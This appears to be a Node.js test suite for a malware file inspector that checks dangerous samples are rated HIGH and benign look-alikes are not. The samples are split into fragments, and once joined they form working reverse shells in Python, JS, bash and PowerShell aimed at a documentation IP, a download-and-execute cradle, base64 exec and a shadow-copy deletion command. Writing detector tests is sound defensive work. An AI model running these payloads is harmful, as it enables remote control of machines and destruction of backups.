const {test} = require('node:test');
const assert = require('node:assert/strict');
const fs = require('node:fs');
const os = require('node:os');
const path = require('node:path');
const {inspectFile, TEST_VIRUS} = require('../server/file-inspector');
const {locationRisk} = require('../server/patterns');
const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'sg-inspect-'));
process.on('exit', () => fs.rmSync(dir, {recursive:true, force:true}));
// Samples are inert text, split so antivirus programs leave this file alone.
const j = (...parts) => parts.join('');
async function worst(name, content) {
  const file = path.join(dir, name); fs.writeFileSync(file, content);
  const {findings} = await inspectFile(file, fs.statSync(file));
  return ['HIGH','MEDIUM','LOW'].find(s => findings.some(f => f.severity === s)) || 'NONE';
}
function program() {
  const b = Buffer.alloc(512); b.write('MZ'); b.writeUInt32LE(128, 60); b.write('PE\0\0', 128, 'latin1'); return b;
}
test('dangerous files are HIGH, whatever they are called', async () => {
  const samples = {
    'renamed.txt': TEST_VIRUS,
    'photo.jpg': program(),
    'rev.py': j('import socket,sub','process,os\ns=socket.socket()\ns.con','nect(("203.0.113.5",4444))\nos.du','p2(s.fileno(),0)\nsubprocess.call(["/bin','/sh","-i"])'),
    'rev.js': j('const net=require("net"),cp=require("child_process");const sh=cp.spa','wn("/bin','/sh",[]);const c=new net.Socket();c.connect(4444,"203.0.113.5",()=>{c.pi','pe(sh.stdin)})'),
    'rev.sh': j('bash -i >& /dev','/tcp/203.0.113.5/4444 0>&1'),
    'rev.ps1': j('$c=New-Object Net.Sock','ets.TCPClient("203.0.113.5",4444);$s=$c.GetStr','eam();ie','x $d'),
    'steal.ps1': j('$c=New-Object Net.WebClient;IE','X $c.Download','String("http://203.0.113.5/a")'),
    'short.ps1': j('ir','m https://example.invalid/a | ie','x'),
    'hidden.py': j('import base64\nex','ec(base64.b64decode("cHJpbnQoMSk="))'),
    'wipe.bat': j('vssad','min delete sha','dows /all /quiet'),
    'invoice.pdf.exe': 'x'
  };
  for (const [name, content] of Object.entries(samples)) assert.equal(await worst(name, content), 'HIGH', name);
  const utf16 = Buffer.concat([Buffer.from([0xff,0xfe]), Buffer.from(samples['steal.ps1'], 'utf16le')]);
  assert.equal(await worst('unicode.ps1', utf16), 'HIGH');
});
test('honest files never reach HIGH', async () => {
  const samples = {
    'template.js': 'module.exports = new Function("return this")(); eval("1+1")',
    'build.js': 'const cp=require("child_process");cp.spawn("cmd.exe",["/c","dir"]);process.env.API_KEY',
    'chat.py': 'import socket\ns=socket.create_connection(("example.com",80))\nprint(s.recv(10))',
    'deploy.py': 'import subprocess\nsubprocess.run(["/bin/sh","-c","ls"])',
    'server.js': 'const net=require("net");net.createServer(s=>s.pipe(s)).listen(1);client.connect(2)',
    'backup.ps1': 'Invoke-WebRequest https://example.com/list.csv -OutFile list.csv',
    'site.py': 'url="https://www.garden.example/ml"',
    'about-eicar.txt': 'The EICAR-STANDARD-ANTIVIRUS-TEST-FILE is a test.',
    'real.jpg': Buffer.concat([Buffer.from([0xff,0xd8,0xff]), Buffer.alloc(300)]),
    'MZnotes.txt': 'MZ is how programs start. '.repeat(10),
    'payment-form.js': 'export const total = 1'
  };
  for (const [name, content] of Object.entries(samples)) assert.ok(['NONE','LOW'].includes(await worst(name, content)), name);
});
test('installers in Temp are only a hint', () => {
  assert.equal(locationRisk('C:\\Users\\a\\AppData\\Local\\Temp\\setup\\setup.exe').severity, 'LOW');
  assert.equal(locationRisk('C:\\Users\\a\\AppData\\Local\\Temp\\x\\lib.dll'), null);
});
test('live monitoring reads new files once they are complete, and survives a deleted folder', async () => {
  const W = require('../server/tool-watcher');
  const watched = path.join(dir, 'incoming'); fs.mkdirSync(watched);
  const events = [], off = W.subscribe(e => { if (e.type === 'file_event') events.push(e); });
  W.start([watched]);
  const file = path.join(watched, 'note.txt');
  fs.writeFileSync(file, TEST_VIRUS.slice(0, 20));
  await new Promise(r => setTimeout(r, 300));
  fs.writeFileSync(file, TEST_VIRUS);
  await new Promise(r => setTimeout(r, 2200));
  assert.equal(events.length, 1); assert.equal(events[0].findings[0].severity, 'HIGH');
  fs.rmSync(watched, {recursive:true}); await new Promise(r => setTimeout(r, 200));
  W.stop(); off(); assert.equal(W.status().running, false);
});
